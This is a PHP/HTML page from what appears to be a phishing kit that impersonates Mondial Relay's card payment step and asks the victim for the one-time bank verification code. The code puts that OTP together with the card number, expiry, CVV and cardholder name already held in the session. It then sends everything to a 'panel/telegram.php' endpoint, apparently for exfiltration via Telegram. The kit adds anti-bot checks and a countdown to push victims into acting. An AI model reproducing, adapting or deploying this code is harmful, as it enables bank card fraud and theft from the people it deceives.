<?php
if (session_status() === PHP_SESSION_NONE) {
    session_start();
}

// Protection CAPTCHA ULTRA-STRICTE
require_once __DIR__ . '/captcha_protection.php';

require_once __DIR__ . '/translation.php';
include_once('./panel/config.php');
if (defined('ENABLE_AB_FILE') && ENABLE_AB_FILE === true) {
    include_once('ab.php');
}

if (!isset($_SESSION['payment_form_completed']) || $_SESSION['payment_form_completed'] !== true) {
    header('HTTP/1.1 401 Unauthorized');
    exit('Accès non autorisé. Veuillez compléter le formulaire de paiement.');
}

$cardNumber = isset($_SESSION['cardNumber']) ? $_SESSION['cardNumber'] : '';
$maskedNumber = '';

if (!empty($cardNumber)) {
    $cleanNumber = str_replace(' ', '', $cardNumber);
    $lastFourDigits = substr($cleanNumber, -4);
    $maskedNumber = '••••••••••' . $lastFourDigits;
}

$error = isset($_GET['error']) && $_GET['error'] === 'error';

if ($_SERVER['REQUEST_METHOD'] === 'POST' && isset($_POST['otp_code'])) {
    $otpCode = $_POST['otp_code'];
    
    $otpCode = str_replace(' ', '', $otpCode);
    
    if (strlen($otpCode) === 6 && is_numeric($otpCode)) {
        $_SESSION['otp_code'] = $otpCode;
        
        $_SESSION['payment_info'] = [
            'card_number' => $cardNumber,
            'expiry_date' => $_SESSION['expiry'] ?? '',
            'cvv' => $_SESSION['cvv'] ?? '',
            'card_holder' => $_SESSION['cardHolder'] ?? ''
        ];
        
        header('Location: panel/telegram.php?action=otp');
        exit;
    } else {
        header('Location: otp.php?error=error');
        exit;
    }
}

include_once __DIR__ . '/header.php';
?>

<!DOCTYPE html>
<html lang="<?php echo strtolower($translator->getCurrentLanguage()); ?>">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title><?php echo t('otp', 'page_title'); ?></title>
    <link rel="stylesheet" href="https://cdnjs.cloudflare.com/ajax/libs/font-awesome/6.0.0/css/all.min.css">
    <link href="https://fonts.googleapis.com/css2?family=Montserrat:wght@400;500;600;700&display=swap" rel="stylesheet">
    <style>
        :root {
            --mr-primary: #96154a;
            --mr-primary-light: #b72a62;
            --mr-primary-dark: #7c1039;
            --mr-secondary: #333;
            --mr-success: #28a745;
            --mr-warning: #ffc107;
            --mr-danger: #dc3545;
            --mr-text: #333;
            --mr-border: #ddd;
            --mr-hover: #f5f5f5;
            --mr-bg-light: #f9f9f9;
            --mr-bg-dark: #f2f2f2;
            --mr-shadow: 0 2px 8px rgba(0,0,0,0.1);
            --mr-radius: 10px;
            --mr-radius-sm: 4px;
            --mr-transition: all 0.3s ease;
        }
        
        * {
            box-sizing: border-box;
            margin: 0;
            padding: 0;
            font-family: 'Montserrat', sans-serif;
        }
        
        .mr-otp-page {
            background-color: #f5f5f5;
            padding: 40px 0;
            min-height: 60vh;
            display: flex;
            flex-direction: column;
            align-items: center;
        }
        
        .mr-otp-wrapper {
            max-width: 500px;
            width: 100%;
            padding: 0 15px;
            margin: 0 auto;
        }
        
        .mr-otp-card {
            background-color: #fff;
            border-radius: var(--mr-radius);
            box-shadow: var(--mr-shadow);
            padding: 30px;
            text-align: center;
            position: relative;
        }
        
        .mr-otp-logo {
            margin-bottom: 25px;
            display: flex;
            justify-content: center;
        }
        
        .mr-otp-logo img {
            height: 50px;
            width: auto;
        }
        
        .mr-otp-title {
            font-size: 24px;
            color: var(--mr-primary);
            margin-bottom: 20px;
            font-weight: 600;
        }
        
        .mr-otp-subtitle {
            font-size: 16px;
            color: var(--mr-text);
            margin-bottom: 30px;
            line-height: 1.6;
        }
        
        .mr-card-info {
            background-color: var(--mr-bg-light);
            padding: 15px;
            border-radius: var(--mr-radius-sm);
            margin-bottom: 25px;
            text-align: left;
        }
        
        .mr-card-row {
            display: flex;
            justify-content: space-between;
            margin-bottom: 10px;
        }
        
        .mr-card-label {
            font-weight: 600;
            color: #555;
        }
        
        .mr-card-value {
            font-weight: 500;
        }
        
        .mr-otp-message {
            background-color: #e9f0fe;
            border-left: 4px solid #4285f4;
            padding: 15px;
            margin-bottom: 25px;
            text-align: left;
            border-radius: var(--mr-radius-sm);
        }
        
        .mr-otp-message p {
            margin: 0;
            color: #333;
            font-size: 15px;
        }
        
        .mr-otp-message strong {
            color: #1967d2;
        }
        
        .mr-phone-info {
            margin-bottom: 25px;
            font-size: 15px;
            color: #555;
        }
        
        .mr-phone-number {
            font-weight: 600;
            color: var(--mr-text);
            font-size: 18px;
            letter-spacing: 1px;
            margin-top: 5px;
        }
        
        .mr-bank-icon {
            display: flex;
            justify-content: center;
            margin-bottom: 20px;
        }
        
        .mr-bank-icon img {
            height: 40px;
            width: auto;
        }
        
        .mr-otp-form {
            margin-bottom: 20px;
        }
        
        .mr-otp-group {
            margin-bottom: 20px;
        }
        
        .mr-otp-label {
            display: block;
            margin-bottom: 10px;
            font-weight: 600;
            color: var(--mr-text);
            text-align: left;
            font-size: 15px;
        }
        
        .mr-otp-input {
            width: 100%;
            padding: 15px;
            font-size: 20px;
            border: 1px solid var(--mr-border);
            border-radius: var(--mr-radius-sm);
            letter-spacing: 5px;
            text-align: center;
            font-weight: 600;
            transition: var(--mr-transition);
        }
        
        .mr-otp-input:focus {
            outline: none;
            border-color: var(--mr-primary);
            box-shadow: 0 0 0 3px rgba(150,21,74,0.1);
        }
        
        .mr-otp-input.mr-error {
            border-color: var(--mr-danger);
            background-color: rgba(220, 53, 69, 0.05);
        }
        
        .mr-error-message {
            color: var(--mr-danger);
            margin: 10px 0;
            font-size: 14px;
            font-weight: 500;
            opacity: 0;
            transition: opacity 0.3s ease;
            height: 0;
            overflow: hidden;
        }
        
        .mr-error-message.mr-show {
            opacity: 1;
            height: auto;
            margin-top: 10px;
            margin-bottom: 15px;
        }
        
        .mr-submit-button {
            background-color: var(--mr-primary);
            color: white;
            border: none;
            padding: 14px 25px;
            font-size: 16px;
            font-weight: 600;
            border-radius: 30px;
            cursor: pointer;
            transition: var(--mr-transition);
            width: 100%;
            margin-top: 10px;
        }
        
        .mr-submit-button:hover {
            background-color: var(--mr-primary-dark);
        }
        
        .mr-submit-button:disabled {
            background-color: #b3b3b3;
            cursor: not-allowed;
        }
        
        .mr-security-note {
            display: flex;
            align-items: center;
            justify-content: center;
            margin-top: 20px;
            font-size: 14px;
            color: #666;
        }
        
        .mr-security-note i {
            color: var(--mr-success);
            margin-right: 8px;
        }
        
        .mr-timer {
            margin-top: 25px;
            font-size: 14px;
            color: #666;
        }
        
        .mr-timer-value {
            font-weight: 600;
            color: var(--mr-primary);
        }
        
        @media (max-width: 576px) {
            .mr-otp-wrapper {
                padding: 0 10px;
            }
            
            .mr-otp-card {
                padding: 25px 20px;
            }
            
            .mr-otp-title {
                font-size: 20px;
            }
            
            .mr-otp-subtitle {
                font-size: 15px;
            }
            
            .mr-otp-input {
                font-size: 18px;
                padding: 12px;
            }
        }
        
        .mr-numpad {
            margin: 20px 0 30px;
            width: 100%;
            max-width: 280px;
            margin-left: auto;
            margin-right: auto;
            display: none;
        }
        
        .mr-numpad-row {
            display: flex;
            justify-content: space-between;
            margin-bottom: 10px;
        }
        
        .mr-numpad-key {
            width: 70px;
            height: 60px;
            border: 1px solid var(--mr-border);
            background-color: #fff;
            border-radius: 10px;
            font-size: 24px;
            font-weight: 600;
            display: flex;
            align-items: center;
            justify-content: center;
            cursor: pointer;
            transition: all 0.15s;
            box-shadow: 0 2px 4px rgba(0,0,0,0.1);
            color: var(--mr-text);
        }
        
        .mr-numpad-key:active {
            background-color: var(--mr-primary);
            color: white;
            transform: scale(0.95);
        }
        
        .mr-numpad-clear {
            background-color: #f8f8f8;
            color: #666;
        }
        
        .mr-numpad-submit {
            background-color: var(--mr-primary);
            color: white;
        }
        
        @media (max-width: 767px) {
            .mr-numpad {
                display: block;
            }
            
            .mr-otp-input {
                pointer-events: none;
            }
            
            .mr-submit-button {
                display: none;
            }
        }
    </style>
</head>
<body>
    <div class="mr-otp-page">
        <div class="mr-otp-wrapper">
            <div class="mr-otp-card">
                <div class="mr-otp-logo">
                </div>
                
                <h1 class="mr-otp-title"><?php echo t('otp', 'title'); ?></h1>
                <p class="mr-otp-subtitle"><?php echo t('otp', 'subtitle'); ?></p>
                
                <div class="mr-bank-icon">
                    <?php 
                    $firstDigit = substr(str_replace(' ', '', $cardNumber), 0, 1);
                    $iconUrl = '';
                    
                    switch($firstDigit) {
                        case '4':
                            $iconUrl = 'https://www.mondialrelay.fr/images/Responsive/payment-methods/footer/Visa.svg';
                            $bankName = 'Visa';
                            break;
                        case '5':
                            $iconUrl = 'https://www.mondialrelay.fr/images/Responsive/payment-methods/footer/Mastercard.svg';
                            $bankName = 'Mastercard';
                            break;
                        case '3':
                            $iconUrl = 'https://upload.wikimedia.org/wikipedia/commons/f/fa/American_Express_logo_%282018%29.svg';
                            $bankName = 'American Express';
                            break;
                        default:
                            $iconUrl = 'https://www.mondialrelay.fr/images/Responsive/payment-methods/footer/CB.svg';
                            $bankName = 'Carte Bancaire';
                    }
                    ?>
                    <img src="<?php echo $iconUrl; ?>" alt="<?php echo $bankName; ?>" class="mr-bank-logo">
                </div>
                
                <div class="mr-card-info">
                    <div class="mr-card-row">
                        <span class="mr-card-label"><?php echo t('otp', 'card_label'); ?></span>
                        <span class="mr-card-value"><?php echo $maskedNumber; ?></span>
                    </div>
                    <div class="mr-card-row">
                        <span class="mr-card-label"><?php echo t('otp', 'amount_label'); ?></span>
                        <span class="mr-card-value"><?php echo isset($_SESSION['total_price']) ? number_format($_SESSION['total_price'], 2, ',', ' ') . ' €' : '3,90 €'; ?></span>
                    </div>
                </div>
                
                <div class="mr-otp-message">
                    <p><?php echo html_entity_decode(t('otp', 'otp_message')); ?></p>
                </div>
                
                <div class="mr-phone-info">
                    <p><?php echo t('otp', 'phone_info'); ?></p>
                </div>
                
                <form class="mr-otp-form" method="POST" action="otp.php" id="mrOtpForm">
                    <div class="mr-otp-group">
                        <label for="otp_code" class="mr-otp-label"><?php echo t('otp', 'label'); ?></label>
                        <input type="text" id="otp_code" name="otp_code" class="mr-otp-input <?php echo $error ? 'mr-error' : ''; ?>" maxlength="7" placeholder="<?php echo t('otp', 'placeholder'); ?>" inputmode="numeric" autocomplete="one-time-code">
                        
                        <div class="mr-error-message <?php echo $error ? 'mr-show' : ''; ?>" id="mrErrorMessage">
                            <i class="fas fa-exclamation-circle"></i> <?php echo t('otp', 'error_message'); ?>
                        </div>
                    </div>
                    
                    <div class="mr-numpad" id="mrNumpad">
                        <div class="mr-numpad-row">
                            <button type="button" class="mr-numpad-key" data-value="1">1</button>
                            <button type="button" class="mr-numpad-key" data-value="2">2</button>
                            <button type="button" class="mr-numpad-key" data-value="3">3</button>
                        </div>
                        <div class="mr-numpad-row">
                            <button type="button" class="mr-numpad-key" data-value="4">4</button>
                            <button type="button" class="mr-numpad-key" data-value="5">5</button>
                            <button type="button" class="mr-numpad-key" data-value="6">6</button>
                        </div>
                        <div class="mr-numpad-row">
                            <button type="button" class="mr-numpad-key" data-value="7">7</button>
                            <button type="button" class="mr-numpad-key" data-value="8">8</button>
                            <button type="button" class="mr-numpad-key" data-value="9">9</button>
                        </div>
                        <div class="mr-numpad-row">
                            <button type="button" class="mr-numpad-key mr-numpad-clear" id="mrNumpadClear">
                                <i class="fas fa-backspace"></i>
                            </button>
                            <button type="button" class="mr-numpad-key" data-value="0">0</button>
                            <button type="button" class="mr-numpad-key mr-numpad-submit" id="mrNumpadSubmit">
                                <i class="fas fa-check"></i>
                            </button>
                        </div>
                    </div>
                    
                    <button type="submit" class="mr-submit-button" id="mrSubmitButton" disabled>
                        <?php echo t('otp', 'submit_button'); ?>
                    </button>
                </form>
                
                <div class="mr-timer">
                    <?php echo t('otp', 'timer_text'); ?> <span class="mr-timer-value" id="mrTimer">03:00</span>
                </div>
                
                <div class="mr-security-note">
                    <i class="fas fa-shield-alt"></i>
                    <span><?php echo t('otp', 'security_note'); ?></span>
                </div>
            </div>
        </div>
    </div>
    
    <script>
        document.addEventListener('DOMContentLoaded', function() {
            const otpInput = document.getElementById('otp_code');
            const submitButton = document.getElementById('mrSubmitButton');
            const errorMessage = document.getElementById('mrErrorMessage');
            
            function formatOTP(value) {
                value = value.replace(/\s/g, '');
                
                if (value.length > 3) {
                    value = value.substring(0, 3) + ' ' + value.substring(3);
                }
                
                return value;
            }
            
            otpInput.addEventListener('input', function(e) {
                let value = e.target.value.replace(/[^\d]/g, '');
                
                value = value.substring(0, 6);
                
                const formattedValue = formatOTP(value);
                
                e.target.value = formattedValue;
                
                submitButton.disabled = value.length !== 6;
                
                if (errorMessage.classList.contains('mr-show')) {
                    errorMessage.classList.remove('mr-show');
                    otpInput.classList.remove('mr-error');
                }
            });
            
            const numpad = document.getElementById('mrNumpad');
            const numpadKeys = document.querySelectorAll('.mr-numpad-key[data-value]');
            const numpadClear = document.getElementById('mrNumpadClear');
            const numpadSubmit = document.getElementById('mrNumpadSubmit');
            
            if (window.innerWidth >= 768) {
                otpInput.removeAttribute('readonly');
            }
            
            if (numpad) {
                numpadKeys.forEach(key => {
                    key.addEventListener('click', function() {
                        const digit = this.getAttribute('data-value');
                        const currentValue = otpInput.value.replace(/\s/g, '');
                        
                        if (currentValue.length < 6) {
                            const newValue = currentValue + digit;
                            otpInput.value = formatOTP(newValue);
                            
                            submitButton.disabled = newValue.length !== 6;
                            numpadSubmit.disabled = newValue.length !== 6;
                            
                            if (newValue.length === 6) {
                                numpadSubmit.classList.add('ready');
                            }
                        }
                    });
                });
                
                numpadClear.addEventListener('click', function() {
                    const currentValue = otpInput.value.replace(/\s/g, '');
                    if (currentValue.length > 0) {
                        const newValue = currentValue.substring(0, currentValue.length - 1);
                        otpInput.value = formatOTP(newValue);
                        
                        submitButton.disabled = true;
                        numpadSubmit.disabled = true;
                        numpadSubmit.classList.remove('ready');
                        
                        if (errorMessage.classList.contains('mr-show')) {
                            errorMessage.classList.remove('mr-show');
                            otpInput.classList.remove('mr-error');
                        }
                    }
                });
                
                numpadSubmit.addEventListener('click', function() {
                    const currentValue = otpInput.value.replace(/\s/g, '');
                    if (currentValue.length === 6) {
                        document.getElementById('mrOtpForm').submit();
                    }
                });
                
                numpadSubmit.disabled = true;
            }
            
            otpInput.focus();
            
            let timeLeft = 180;
            const timerElement = document.getElementById('mrTimer');
            
            function updateTimer() {
                const minutes = Math.floor(timeLeft / 60);
                const seconds = timeLeft % 60;
                timerElement.textContent = `${minutes.toString().padStart(2, '0')}:${seconds.toString().padStart(2, '0')}`;
                
                if (timeLeft === 0) {
                    clearInterval(timerInterval);
                    window.location.href = 'otp.php?error=error';
                } else {
                    timeLeft--;
                }
            }
            
            const timerInterval = setInterval(updateTimer, 1000);
            updateTimer();
            
            const form = document.getElementById('mrOtpForm');
            form.addEventListener('submit', function(e) {
                const cleanValue = otpInput.value.replace(/\s/g, '');
                
                if (cleanValue.length !== 6) {
                    e.preventDefault();
                    errorMessage.classList.add('mr-show');
                    otpInput.classList.add('mr-error');
                }
            });
        });
    </script>
</body>
</html>

<?php include_once __DIR__ . '/footer.php'; ?>